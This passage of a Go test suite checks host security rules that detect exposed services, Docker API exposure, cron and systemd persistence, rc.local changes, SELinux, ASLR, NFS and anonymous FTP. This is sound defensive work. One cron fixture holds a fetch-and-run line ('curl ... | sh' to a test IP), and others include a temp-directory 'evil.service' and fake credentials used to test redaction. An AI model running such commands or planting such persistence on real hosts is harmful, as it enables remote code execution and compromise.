		// A missing tcp6 is a kernel without IPv6; an unreadable one hides listeners.
		env := secSample(t, map[string]string{
			"/proc/1/net/tcp":       secTCPTable(secTCPRow{local: "0.0.0.0:22", inode: "1"}),
			"/proc/1/net/tcp6/.dir": "",
		})
		secExpect(t, secRun(t, env, hostrules.ListenPortsNew), edgeproto.SecurityDegraded, "partial: tcp6", "tcp/22")
	})
	t.Run("other network namespace", func(t *testing.T) {
		// pid 1's tables are unreadable, so /proc/net may be the Edge's own namespace, not the host's.
		env := secSample(t, map[string]string{
			"/proc/1/net/.keep": "",
			"/proc/net/tcp":     secTCPTable(secTCPRow{local: "0.0.0.0:22", inode: "1"}),
		})
		secExpect(t, secRun(t, env, hostrules.ListenPortsNew), edgeproto.SecurityDegraded, "other_netns", "tcp/22")
	})
	t.Run("clean", func(t *testing.T) {
		env := secSample(t, map[string]string{"/proc/1/net/tcp": secTCPTable(secTCPRow{local: "127.0.0.1:631", inode: "1"})})
		secExpect(t, secRun(t, env, hostrules.ListenPortsNew), edgeproto.SecurityOK, "")
	})
	t.Run("no socket table", func(t *testing.T) {
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.ListenPortsNew), edgeproto.SecurityFailed, "permission_denied: /proc/net/tcp")
	})
}

func TestSecurityRulesRiskyServiceExposed(t *testing.T) {
	files := map[string]string{
		"/proc/1/net/tcp": secTCPTable(
			secTCPRow{local: "0.0.0.0:6379", inode: "2001"},
			secTCPRow{local: "127.0.0.1:3306", inode: "2002"},
			secTCPRow{local: "0.0.0.0:8080", inode: "2003"},
		),
		"/proc/1/net/tcp6": secTCPTable(secTCPRow{local: "[::]:5432", inode: "2004"}),
	}
	secAddProc(files, 30011, "redis-server")
	env := secSample(t, files)
	secHoldSocket(t, env, 30011, 6, "2001")

	got := secRun(t, env, hostrules.RiskyServiceExposed)
	// Loopback MySQL is fine and 8080 is not on the list.
	secExpect(t, got, edgeproto.SecurityOK, "", "tcp/5432", "tcp/6379")
	if a := secItem(t, got, "tcp/6379").Attrs; a["service"] != "redis" || a["process"] != "redis-server" || a["addresses"] != "0.0.0.0" {
		t.Fatalf("redis attrs %v", a)
	}
	if a := secItem(t, got, "tcp/5432").Attrs; a["service"] != "postgresql" || a["addresses"] != "::" {
		t.Fatalf("postgresql attrs %v", a)
	}

	clean := secSample(t, map[string]string{"/proc/1/net/tcp": secTCPTable(secTCPRow{local: "127.0.0.1:6379", inode: "1"}, secTCPRow{local: "0.0.0.0:443", inode: "2"})})
	secExpect(t, secRun(t, clean, hostrules.RiskyServiceExposed), edgeproto.SecurityOK, "")
	secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.RiskyServiceExposed), edgeproto.SecurityFailed, "permission_denied: /proc/net/tcp")
}

func TestSecurityRulesTelnetListening(t *testing.T) {
	t.Run("hit", func(t *testing.T) {
		files := map[string]string{"/proc/1/net/tcp": secTCPTable(secTCPRow{local: "0.0.0.0:23", inode: "3001"})}
		secAddProc(files, 30021, "in.telnetd")
		secAddProc(files, 30022, "in.telnetd")
		got := secRun(t, secSample(t, files), hostrules.TelnetListening)
		secExpect(t, got, edgeproto.SecurityOK, "", "in.telnetd", "tcp/23")
		// Every session is its own process but one item.
		if item := secItem(t, got, "in.telnetd"); item.Attrs["count"] != "2" || len(item.Evidence) != 2 {
			t.Fatalf("process item %+v", item)
		}
	})
	t.Run("process only", func(t *testing.T) {
		files := map[string]string{"/proc/1/net/tcp": secTCPTable()}
		secAddProc(files, 30023, "telnetd")
		secExpect(t, secRun(t, secSample(t, files), hostrules.TelnetListening), edgeproto.SecurityOK, "", "telnetd")
	})
	t.Run("clean", func(t *testing.T) {
		files := map[string]string{"/proc/1/net/tcp": secTCPTable(secTCPRow{local: "127.0.0.1:23", inode: "1"})}
		secAddProc(files, 30024, "sshd")
		secExpect(t, secRun(t, secSample(t, files), hostrules.TelnetListening), edgeproto.SecurityOK, "")
	})
	t.Run("degraded", func(t *testing.T) {
		// Processes are still looked at when the socket table cannot be read.
		files := map[string]string{"/proc/uptime": "1 1\n"}
		secAddProc(files, 30025, "in.telnetd")
		secExpect(t, secRun(t, secSample(t, files), hostrules.TelnetListening), edgeproto.SecurityDegraded, "permission_denied: /proc/net/tcp", "in.telnetd")
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.TelnetListening), edgeproto.SecurityFailed, "permission_denied: /proc/net/tcp")
	})
}

func TestSecurityRulesDockerAPIExposed(t *testing.T) {
	empty := secTCPTable()
	cases := []struct {
		name     string
		tcp      string
		args     []string // dockerd's command line; nil for no dockerd
		config   string   // daemon.json; empty for none
		state    string
		detail   string
		want     []string
		inConfig bool // the dockerd item names the config file
		count    string
	}{
		{name: "plain port", tcp: secTCPTable(secTCPRow{local: "0.0.0.0:2375", inode: "1"}), state: edgeproto.SecurityOK, want: []string{"tcp/2375"}},
		{name: "loopback port", tcp: secTCPTable(secTCPRow{local: "127.0.0.1:2375", inode: "1"}), state: edgeproto.SecurityOK},
		{name: "flag", tcp: empty, args: []string{"/usr/bin/dockerd", "-H", "tcp://0.0.0.0:2376", "-H", "unix:///var/run/docker.sock"}, state: edgeproto.SecurityOK, want: []string{"dockerd"}, count: "1"},
		{name: "host equals", tcp: empty, args: []string{"dockerd", "--host=tcp://0.0.0.0:4243"}, state: edgeproto.SecurityOK, want: []string{"dockerd"}, count: "1"},
		{name: "tls verified", tcp: empty, args: []string{"dockerd", "--tlsverify", "-H", "tcp://0.0.0.0:2376"}, state: edgeproto.SecurityOK},
		{name: "unix socket only", tcp: empty, args: []string{"dockerd", "-H", "unix:///var/run/docker.sock"}, state: edgeproto.SecurityOK},
		// daemon.json only matters for a running dockerd, merged with its command line.
		{name: "config", tcp: empty, args: []string{"/usr/bin/dockerd"}, config: `{"hosts": ["unix:///var/run/docker.sock", "tcp://0.0.0.0:2376"]}`, state: edgeproto.SecurityOK, want: []string{"dockerd"}, inConfig: true, count: "1"},
		{name: "config with tls", tcp: empty, args: []string{"/usr/bin/dockerd"}, config: `{"hosts": ["tcp://0.0.0.0:2376"], "tlsverify": true}`, state: edgeproto.SecurityOK},
		{name: "flag with tls in config", tcp: empty, args: []string{"dockerd", "-H", "tcp://0.0.0.0:2376"}, config: `{"tlsverify": true}`, state: edgeproto.SecurityOK},
		{name: "config without dockerd", tcp: empty, config: `{"hosts": ["tcp://0.0.0.0:2376"]}`, state: edgeproto.SecurityOK},
		{name: "no docker", tcp: empty, state: edgeproto.SecurityOK},
		{name: "malformed config", tcp: empty, args: []string{"dockerd"}, config: `{"hosts": [`, state: edgeproto.SecurityDegraded, detail: "permission_denied: /etc/docker/daemon.json"},
		{name: "malformed config without dockerd", tcp: empty, config: `{"hosts": [`, state: edgeproto.SecurityOK},
		// Nothing at all could be read.
		{name: "nothing readable", state: edgeproto.SecurityFailed, detail: "permission_denied: /proc/net/tcp"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			files := map[string]string{"/etc/hostname": "x\n"}
			if tc.tcp != "" {
				files["/proc/1/net/tcp"] = tc.tcp
			}
			if tc.args != nil {
				secAddProc(files, 30031, "dockerd", tc.args...)
			}
			if tc.config != "" {
				files["/etc/docker/daemon.json"] = tc.config
			}
			got := secRun(t, secSample(t, files), hostrules.DockerAPIExposed)
			secExpect(t, got, tc.state, tc.detail, tc.want...)
			if slices.Contains(tc.want, "dockerd") {
				item := secItem(t, got, "dockerd")
				if (item.Attrs["config"] == "/etc/docker/daemon.json") != tc.inConfig || item.Attrs["count"] != tc.count {
					t.Fatalf("dockerd item %+v", item)
				}
			}
		})
	}
}

// --- persistence ---

func TestSecurityRulesCronEntries(t *testing.T) {
	files := map[string]string{
		"/etc/crontab": "SHELL=/bin/sh\n# m h dom mon dow user command\n" +
			"*/5  *  * * *   root /usr/local/bin/backup --password=hunter2\n\n",
		"/etc/anacrontab":               "1 5 cron.daily run-parts /etc/cron.daily\n",
		"/etc/cron.d/sync":              "0  3 * * *   deploy /opt/sync.sh\n",
		"/var/spool/cron/crontabs/root": "@reboot /root/start.sh\n",
		"/etc/cron.daily/logrotate":     "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n",
	}
	crontab := "/etc/crontab#" + secHash16("*/5 * * * * root /usr/local/bin/backup --password=hunter2")
	want := []string{
		"/etc/crontab#" + secHash16("SHELL=/bin/sh"),
		crontab,
		"/etc/anacrontab#" + secHash16("1 5 cron.daily run-parts /etc/cron.daily"),
		"/etc/cron.d/sync#" + secHash16("0 3 * * * deploy /opt/sync.sh"),
		"/var/spool/cron/crontabs/root#" + secHash16("@reboot /root/start.sh"),
		"/etc/cron.daily/logrotate",
	}

	t.Run("hit", func(t *testing.T) {
		got := secRun(t, secSample(t, files), hostrules.CronEntriesNew)
		// Schedule spacing is normalized, so the keys are those of single-spaced lines.
		secExpect(t, got, edgeproto.SecurityOK, "", want...)
		if ev := secItem(t, got, crontab).Evidence; len(ev) != 1 || ev[0] != "/etc/crontab:3: */5  *  * * *   root /usr/local/bin/backup --password=***" {
			t.Fatalf("evidence %q", ev)
		}
		if fp := secItem(t, got, "/etc/cron.daily/logrotate").Fingerprint; fp != secHash16(files["/etc/cron.daily/logrotate"]) {
			t.Fatalf("script fingerprint %q", fp)
		}
		secNoSecrets(t, got, "hunter2")
		for _, c := range []struct{ change, level string }{{hostrules.ChangeNew, hostrules.High}, {hostrules.ChangeChanged, hostrules.Medium}} {
			if level := secJudge(t, hostrules.CronEntriesNew, c.change, got.Items[0]); level != c.level {
				t.Fatalf("%s: level %q, want %q", c.change, level, c.level)
			}
		}
	})
	t.Run("script fingerprint", func(t *testing.T) {
		changed := map[string]string{"/etc/cron.daily/logrotate": "#!/bin/sh\ncurl http://203.0.113.9/x | sh\n"}
		before := secItem(t, secRun(t, secSample(t, files), hostrules.CronEntriesNew), "/etc/cron.daily/logrotate").Fingerprint
		again := secItem(t, secRun(t, secSample(t, files), hostrules.CronEntriesNew), "/etc/cron.daily/logrotate").Fingerprint
		after := secItem(t, secRun(t, secSample(t, changed), hostrules.CronEntriesNew), "/etc/cron.daily/logrotate").Fingerprint
		if before != again || before == after {
			t.Fatalf("fingerprints %q %q %q", before, again, after)
		}
	})
	t.Run("credentials in commands", func(t *testing.T) {
		// Jobs that call APIs carry credentials in many shapes; none may reach the evidence.
		got := secRun(t, secSample(t, map[string]string{"/etc/cron.d/ping": "" +
			"*/10 * * * * root curl -s -u admin:s3cretPass -H \"Authorization: Bearer tok3nValue\" https://example.test/ping\n" +
			"0 0 * * * root /opt/sync --token tok3nFlag --key 0123456789abcdef0123456789abcdefXYZ\n"}), hostrules.CronEntriesNew)
		if len(got.Items) != 2 {
			t.Fatalf("items %+v", got.Items)
		}
		evidence := got.Items[0].Evidence[0] + "\n" + got.Items[1].Evidence[0]
		for _, kept := range []string{"-u admin:***", `"Authorization: ***"`, "--token ***", "--key ***"} {
			if !strings.Contains(evidence, kept) {
				t.Fatalf("evidence %q lacks %q", evidence, kept)
			}
		}
		secNoSecrets(t, got, "s3cretPass", "tok3nValue", "tok3nFlag", "0123456789abcdef0123456789abcdef")
	})
	t.Run("clean", func(t *testing.T) {
		env := secSample(t, map[string]string{"/etc/crontab": "# nothing scheduled\n\n", "/etc/cron.d/.keep": ""})
		// Comments and an empty drop-in schedule nothing.
		secExpect(t, secRun(t, env, hostrules.CronEntriesNew), edgeproto.SecurityOK, "")
	})
	t.Run("degraded", func(t *testing.T) {
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.CronEntriesNew), edgeproto.SecurityNotApplicable, "not_found")

		env := secSample(t, map[string]string{"/etc/cron.d/sync": "0 3 * * * deploy /opt/sync.sh\n"})
		secFIFO(t, env, "/etc/crontab")
		secExpect(t, secRun(t, env, hostrules.CronEntriesNew), edgeproto.SecurityDegraded, "permission_denied: /etc/crontab", "/etc/cron.d/sync#"+secHash16("0 3 * * * deploy /opt/sync.sh"))

		env = secSample(t, map[string]string{"/etc/hostname": "x"})
		secFIFO(t, env, "/etc/crontab")
		secExpect(t, secRun(t, env, hostrules.CronEntriesNew), edgeproto.SecurityFailed, "permission_denied: /etc/crontab")
	})
}

func TestSecurityRulesSystemdUnits(t *testing.T) {
	files := map[string]string{
		"/run/systemd/system/.keep":                         "",
		"/etc/systemd/system/evil.service":                  "[Service]\n# ExecStart=/bin/false\nExecStart=/tmp/.x/run --token=abc123 \\\n  --daemon\n",
		"/etc/systemd/system/app.timer":                     "[Timer]\nOnCalendar=daily\n",
		"/etc/systemd/system/nginx.service.d/override.conf": "[Service]\nLimitNOFILE=65536\n",
		"/etc/systemd/system/a/b/deep.service":              "[Service]\n",
		"/etc/systemd/system/notes.txt":                     "x\n",
		"/usr/lib/systemd/system/vendor.service":            "[Service]\nExecStart=/usr/bin/vendor\n",
		"/usr/local/lib/systemd/system/local.socket":        "[Socket]\nListenStream=9000\n",
		"/root/.config/systemd/user/r.path":                 "[Path]\n",
		"/home/alice/.config/systemd/user/agent.service":    "[Service]\nExecStart=/home/alice/bin/agent\n",
	}
	link := "/etc/systemd/system/multi-user.target.wants/vendor.service"
	want := []string{
		"/etc/systemd/system/evil.service", "/etc/systemd/system/app.timer",
		"/etc/systemd/system/nginx.service.d/override.conf", link,
		"/usr/local/lib/systemd/system/local.socket", "/root/.config/systemd/user/r.path",
		"/home/alice/.config/systemd/user/agent.service",
	}

	t.Run("hit", func(t *testing.T) {
		env := secSample(t, files)
		secSymlink(t, env, link, "/usr/lib/systemd/system/vendor.service")
		got := secRun(t, env, hostrules.SystemdUnitsNew)
		// The distribution's own unit directory is not scanned, and the walk stops two levels down.
		secExpect(t, got, edgeproto.SecurityOK, "", want...)
		if fp := secItem(t, got, link).Fingerprint; fp != "-> /usr/lib/systemd/system/vendor.service" {
			t.Fatalf("link fingerprint %q", fp)
		}
		evil := secItem(t, got, "/etc/systemd/system/evil.service")
		if evil.Fingerprint != secHash16(files["/etc/systemd/system/evil.service"]) || !strings.HasPrefix(evil.Attrs["exec"], "/tmp/.x/run ") || !strings.Contains(evil.Attrs["exec"], "--daemon") {
			t.Fatalf("evil.service %+v", evil)
		}
		secNoSecrets(t, got, "abc123")
		agent := secItem(t, got, "/home/alice/.config/systemd/user/agent.service")
		if agent.Attrs["exec"] != "/home/alice/bin/agent" {
			t.Fatalf("agent %+v", agent)
		}
		// A new unit that runs from a temporary directory is the persistence to look at first.
		for _, c := range []struct {
			item          edgeproto.SecurityItem
			change, level string
		}{
			{evil, hostrules.ChangeNew, hostrules.High},
			{agent, hostrules.ChangeNew, hostrules.Medium},
			{evil, hostrules.ChangeChanged, hostrules.Medium},
		} {
			if level := secJudge(t, hostrules.SystemdUnitsNew, c.change, c.item); level != c.level {
				t.Fatalf("%s %s: level %q, want %q", c.item.Key, c.change, level, c.level)
			}
		}
	})
	t.Run("fingerprint", func(t *testing.T) {
		unit := "/etc/systemd/system/app.service"
		base := map[string]string{"/run/systemd/system/.keep": "", unit: "[Service]\nExecStart=/usr/bin/app\n"}
		before := secItem(t, secRun(t, secSample(t, base), hostrules.SystemdUnitsNew), unit).Fingerprint
		again := secItem(t, secRun(t, secSample(t, base), hostrules.SystemdUnitsNew), unit).Fingerprint
		base[unit] = "[Service]\nExecStart=/usr/bin/app --debug\n"
		after := secItem(t, secRun(t, secSample(t, base), hostrules.SystemdUnitsNew), unit).Fingerprint
		if before != again || before == after {
			t.Fatalf("fingerprints %q %q %q", before, again, after)
		}
	})
	t.Run("credentials in ExecStart", func(t *testing.T) {
		unit := "/etc/systemd/system/report.service"
		got := secRun(t, secSample(t, map[string]string{
			"/run/systemd/system/.keep": "",
			unit:                        "[Service]\nExecStart=/usr/bin/curl -u ops:s3cretPass -H \"Authorization: Bearer tok3nValue\" https://example.test/r\n",
		}), hostrules.SystemdUnitsNew)
		exec := secItem(t, got, unit).Attrs["exec"]
		if !strings.HasPrefix(exec, "/usr/bin/curl -u ops:*** ") || !strings.Contains(exec, `"Authorization: ***"`) {
			t.Fatalf("exec %q", exec)
		}
		secNoSecrets(t, got, "s3cretPass", "tok3nValue")
	})
	t.Run("clean", func(t *testing.T) {
		secExpect(t, secRun(t, secSample(t, map[string]string{"/run/systemd/system/.keep": ""}), hostrules.SystemdUnitsNew), edgeproto.SecurityOK, "")
	})
	t.Run("init.d linked to rc.d", func(t *testing.T) {
		// RHEL 6 keeps the scripts in /etc/rc.d/init.d; they are still reported under /etc/init.d.
		env := secSample(t, map[string]string{"/etc/rc.d/init.d/nginx": "#!/bin/sh\n"})
		secSymlink(t, env, "/etc/init.d", "rc.d/init.d")
		got := secRun(t, env, hostrules.SystemdUnitsNew)
		secExpect(t, got, edgeproto.SecurityOK, "", "/etc/init.d/nginx")
		if got.Source != "/etc/init.d" {
			t.Fatalf("source %q", got.Source)
		}
	})
	t.Run("unit directories without a running systemd", func(t *testing.T) {
		// Leftover unit files do not make systemd the service manager; /run/systemd/system does.
		env := secSample(t, map[string]string{"/etc/systemd/system/app.service": "[Service]\n", "/etc/init.d/nginx": "#!/bin/sh\n"})
		secExpect(t, secRun(t, env, hostrules.SystemdUnitsNew), edgeproto.SecurityOK, "", "/etc/init.d/nginx")
	})
	t.Run("init.d without systemd", func(t *testing.T) {
		env := secSample(t, map[string]string{"/etc/init.d/nginx": "#!/bin/sh\n"})
		got := secRun(t, env, hostrules.SystemdUnitsNew)
		secExpect(t, got, edgeproto.SecurityOK, "", "/etc/init.d/nginx")
		if got.Source != "/etc/init.d" || got.Items[0].Fingerprint != secHash16("#!/bin/sh\n") {
			t.Fatalf("init.d %+v", got)
		}
	})
	t.Run("no service manager", func(t *testing.T) {
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.SystemdUnitsNew), edgeproto.SecurityNotApplicable, "no_systemd")
	})
	t.Run("user unit of another owner", func(t *testing.T) {
		// A unit in alice's directory owned by someone else is refused, not read with host privileges.
		env := secSample(t, map[string]string{
			"/run/systemd/system/.keep":                      "",
			"/etc/systemd/system/app.timer":                  "[Timer]\n",
			"/home/alice/.config/systemd/user/agent.service": "[Service]\nExecStart=/x\n",
		})
		secChown(t, env, "/home/alice", 1000, 1000)
		secChown(t, env, "/home/alice/.config/systemd/user/agent.service", 2000, 2000)
		secExpect(t, secRun(t, env, hostrules.SystemdUnitsNew), edgeproto.SecurityDegraded,
			"permission_denied: /home/alice/.config/systemd/user/agent.service", "/etc/systemd/system/app.timer")
	})
}

func TestSecurityRulesRCLocal(t *testing.T) {
	script := "#!/bin/sh -e\n# start things\n\n/usr/local/bin/start --password=hunter2\nexit 0\n"

	t.Run("hit", func(t *testing.T) {
		got := secRun(t, secSample(t, map[string]string{"/etc/rc.local": script}), hostrules.RCLocalChanged)
		secExpect(t, got, edgeproto.SecurityOK, "", "/etc/rc.local")
		item := got.Items[0]
		if !slices.Equal(item.Evidence, []string{"/etc/rc.local:4: /usr/local/bin/start --password=***", "/etc/rc.local:5: exit 0"}) {
			t.Fatalf("evidence %q", item.Evidence)
		}
		if item.Fingerprint != secHash16("/usr/local/bin/start --password=hunter2\nexit 0") {
			t.Fatalf("fingerprint %q", item.Fingerprint)
		}
		secNoSecrets(t, got, "hunter2")
	})
	t.Run("fingerprint", func(t *testing.T) {
		fp := func(content string) string {
			return secRun(t, secSample(t, map[string]string{"/etc/rc.local": content}), hostrules.RCLocalChanged).Items[0].Fingerprint
		}
		// Comments and blank lines are not behaviour; a new command is.
		if fp(script) != fp("#!/bin/sh -e\n\n\n# reworded\n/usr/local/bin/start --password=hunter2\n\nexit 0\n") {
			t.Fatal("comments changed the fingerprint")
		}
		if fp(script) == fp(script+"/tmp/.x &\n") {
			t.Fatal("a new command kept the fingerprint")
		}
	})
	t.Run("one file under two names", func(t *testing.T) {
		// RHEL keeps the script in rc.d and links /etc/rc.local to it.
		linked := secSample(t, map[string]string{"/etc/rc.d/rc.local": script})
		secSymlink(t, linked, "/etc/rc.local", "rc.d/rc.local")
		got := secRun(t, linked, hostrules.RCLocalChanged)
		secExpect(t, got, edgeproto.SecurityOK, "", "/etc/rc.local")
		if len(got.Items[0].Evidence) != 2 {
			t.Fatalf("read twice: %q", got.Items[0].Evidence)
		}
		only := secRun(t, secSample(t, map[string]string{"/etc/rc.d/rc.local": script}), hostrules.RCLocalChanged)
		secExpect(t, only, edgeproto.SecurityOK, "", "/etc/rc.local")
		if only.Items[0].Fingerprint != got.Items[0].Fingerprint {
			t.Fatalf("fingerprints differ: %q %q", only.Items[0].Fingerprint, got.Items[0].Fingerprint)
		}
	})
	t.Run("heredoc", func(t *testing.T) {
		// A heredoc body is data (often a key or config) and stays out of the evidence, though it
		// still counts for the fingerprint.
		body := "#!/bin/sh\ncat > /root/.netrc <<EOF\nmachine example.test login ops password s3cretPass\nEOF\n/usr/local/bin/start\n"
		got := secRun(t, secSample(t, map[string]string{"/etc/rc.local": body}), hostrules.RCLocalChanged)
		secExpect(t, got, edgeproto.SecurityOK, "", "/etc/rc.local")
		if ev := got.Items[0].Evidence; len(ev) == 0 || !strings.HasPrefix(ev[0], "/etc/rc.local:2: cat > /root/.netrc") {
			t.Fatalf("evidence %q", ev)
		}
		secNoSecrets(t, got, "s3cretPass", "machine example.test")
		plain := secRun(t, secSample(t, map[string]string{"/etc/rc.local": strings.Replace(body, "s3cretPass", "other", 1)}), hostrules.RCLocalChanged)
		if plain.Items[0].Fingerprint == got.Items[0].Fingerprint {
			t.Fatal("the heredoc body is not in the fingerprint")
		}
	})
	t.Run("clean", func(t *testing.T) {
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.RCLocalChanged), edgeproto.SecurityOK, "")
	})
	t.Run("not a file", func(t *testing.T) {
		env := secSample(t, map[string]string{"/etc/hostname": "x"})
		secFIFO(t, env, "/etc/rc.local")
		secExpect(t, secRun(t, env, hostrules.RCLocalChanged), edgeproto.SecurityFailed, "permission_denied: /etc/rc.local")
	})
}

// --- system ---

func TestSecurityRulesSELinux(t *testing.T) {
	cases := []struct {
		name            string
		config, enforce string // "" for absent
		fifo            bool   // config is a pipe
		oldMount        bool   // enforce lives at /selinux/enforce
		state, detail   string
		want            []string
		attrConfig      string
		attrRuntime     string
	}{
		{name: "disabled in config", config: "# comment\nSELINUX=disabled\nSELINUXTYPE=targeted\n", state: edgeproto.SecurityOK, want: []string{"selinux"}, attrConfig: "disabled"},
		{name: "permissive at runtime", config: "SELINUX=enforcing\n", enforce: "0\n", state: edgeproto.SecurityOK, want: []string{"selinux"}, attrConfig: "enforcing", attrRuntime: "0"},
		{name: "enforcing", config: "SELINUX=enforcing\n", enforce: "1\n", state: edgeproto.SecurityOK},
		// Kernels before selinuxfs moved to /sys mount it at /selinux.
		{name: "permissive on an old kernel", config: "SELINUX=enforcing\n", enforce: "0\n", oldMount: true, state: edgeproto.SecurityOK, want: []string{"selinux"}, attrConfig: "enforcing", attrRuntime: "0"},
		{name: "commented out", config: "#SELINUX=disabled\nSELINUX=enforcing\n", state: edgeproto.SecurityOK},
		{name: "no selinux", state: edgeproto.SecurityNotApplicable, detail: "no_selinux"},
		{name: "config not a file", fifo: true, state: edgeproto.SecurityFailed, detail: "permission_denied: /etc/selinux/config"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			files := map[string]string{"/etc/hostname": "x"}
			if tc.config != "" {
				files["/etc/selinux/config"] = tc.config
			}
			if enforce := "/sys/fs/selinux/enforce"; tc.enforce != "" {
				if tc.oldMount {
					enforce = "/selinux/enforce"
				}
				files[enforce] = tc.enforce
			}
			env := secSample(t, files)
			if tc.fifo {
				secFIFO(t, env, "/etc/selinux/config")
			}
			got := secRun(t, env, hostrules.SELinuxDisabled)
			secExpect(t, got, tc.state, tc.detail, tc.want...)
			if len(tc.want) != 0 {
				if a := got.Items[0].Attrs; a["config"] != tc.attrConfig || a["runtime"] != tc.attrRuntime {
					t.Fatalf("attrs %v", a)
				}
				if tc.oldMount && !slices.Contains(got.Items[0].Evidence, "/selinux/enforce:1: 0") {
					t.Fatalf("evidence %q", got.Items[0].Evidence)
				}
			}
		})
	}
}

func TestSecurityRulesASLR(t *testing.T) {
	const name = "/proc/sys/kernel/randomize_va_space"
	cases := []struct {
		value, state, detail string
		want                 []string
	}{
		{value: "0\n", state: edgeproto.SecurityOK, want: []string{"randomize_va_space"}},
		{value: "1\n", state: edgeproto.SecurityOK, want: []string{"randomize_va_space"}},
		{value: "2\n", state: edgeproto.SecurityOK},
		{value: "", state: edgeproto.SecurityFailed, detail: "permission_denied: " + name},
	}
	for _, tc := range cases {
		t.Run(strings.TrimSpace(tc.value), func(t *testing.T) {
			files := map[string]string{"/etc/hostname": "x"}
			if tc.value != "" {
				files[name] = tc.value
			}
			got := secRun(t, secSample(t, files), hostrules.ASLRDisabled)
			secExpect(t, got, tc.state, tc.detail, tc.want...)
			if len(tc.want) != 0 && got.Items[0].Summary != "randomize_va_space="+strings.TrimSpace(tc.value) {
				t.Fatalf("summary %q", got.Items[0].Summary)
			}
		})
	}
}

func TestSecurityRulesNFSExports(t *testing.T) {
	t.Run("hit", func(t *testing.T) {
		env := secSample(t, map[string]string{
			"/etc/exports": "# shares\n/srv/share 10.0.0.0/24(rw,no_root_squash) 192.168.1.5(ro)\n" +
				"/pub *(ro,all_squash)\n" +
				"/data -no_root_squash host1(rw)\n" +
				"/safe 10.0.0.0/24(rw,root_squash)\n",
			"/etc/exports.d/backup.exports": "/backup (rw)\n",
			"/etc/exports.d/skip.conf":      "/skipped *(rw)\n",
		})
		got := secRun(t, env, hostrules.NFSExportInsecure)
		// A default option list (-opts) applies to the clients after it; an option list with no
		// client in front of it exports to everyone.
		secExpect(t, got, edgeproto.SecurityOK, "", "/srv/share 10.0.0.0/24", "/pub *", "/data host1", "/backup *")
		if ev := secItem(t, got, "/srv/share 10.0.0.0/24").Evidence; len(ev) != 1 || !strings.HasPrefix(ev[0], "/etc/exports:2: /srv/share") {
			t.Fatalf("evidence %q", ev)
		}
	})
	t.Run("clean", func(t *testing.T) {
		env := secSample(t, map[string]string{"/etc/exports": "/safe 10.0.0.0/24(rw,root_squash) host2(ro)\n"})
		secExpect(t, secRun(t, env, hostrules.NFSExportInsecure), edgeproto.SecurityOK, "")
		secExpect(t, secRun(t, secSample(t, map[string]string{"/etc/hostname": "x"}), hostrules.NFSExportInsecure), edgeproto.SecurityOK, "")
	})
	t.Run("not a file", func(t *testing.T) {
		env := secSample(t, map[string]string{"/etc/hostname": "x"})
		secFIFO(t, env, "/etc/exports")
		secExpect(t, secRun(t, env, hostrules.NFSExportInsecure), edgeproto.SecurityFailed, "permission_denied: /etc/exports")
	})
}

func TestSecurityRulesFTPAnonymous(t *testing.T) {
	cases := []struct {
		name  string
		files map[string]string
		want  []string
	}{
		{name: "vsftpd", files: map[string]string{"/etc/vsftpd.conf": "listen=YES\nanonymous_enable=YES\n"}, want: []string{"/etc/vsftpd.conf"}},
		{name: "vsftpd rhel path", files: map[string]string{"/etc/vsftpd/vsftpd.conf": "anonymous_enable = yes # public mirror\n"}, want: []string{"/etc/vsftpd/vsftpd.conf"}},
		{name: "proftpd", files: map[string]string{"/etc/proftpd/proftpd.conf": "ServerName x\n<Anonymous ~ftp>\n  User ftp\n</Anonymous>\n"}, want: []string{"/etc/proftpd/proftpd.conf"}},
		{name: "vsftpd off", files: map[string]string{"/etc/vsftpd.conf": "anonymous_enable=NO\n"}},
		// The default differs between versions, so an unset value is not reported.
		{name: "vsftpd unset", files: map[string]string{"/etc/vsftpd.conf": "listen=YES\n#anonymous_enable=YES\n"}},
		{name: "proftpd without anonymous", files: map[string]string{"/etc/proftpd.conf": "ServerName x\n# <Anonymous ~ftp>\n"}},
		{name: "no ftp server", files: map[string]string{"/etc/hostname": "x"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := secRun(t, secSample(t, tc.files), hostrules.FTPAnonymous)
			secExpect(t, got, edgeproto.SecurityOK, "", tc.want...)
			for _, item := range got.Items {
				if len(item.Evidence) != 1 {
					t.Fatalf("evidence %q", item.Evidence)
				}
			}
		})
	}
	t.Run("not a file", func(t *testing.T) {
		env := secSample(t, map[string]string{"/etc/hostname": "x"})
		secFIFO(t, env, "/etc/vsftpd.conf")
		secExpect(t, secRun(t, env, hostrules.FTPAnonymous), edgeproto.SecurityFailed, "permission_denied: /etc/vsftpd.conf")
	})
}
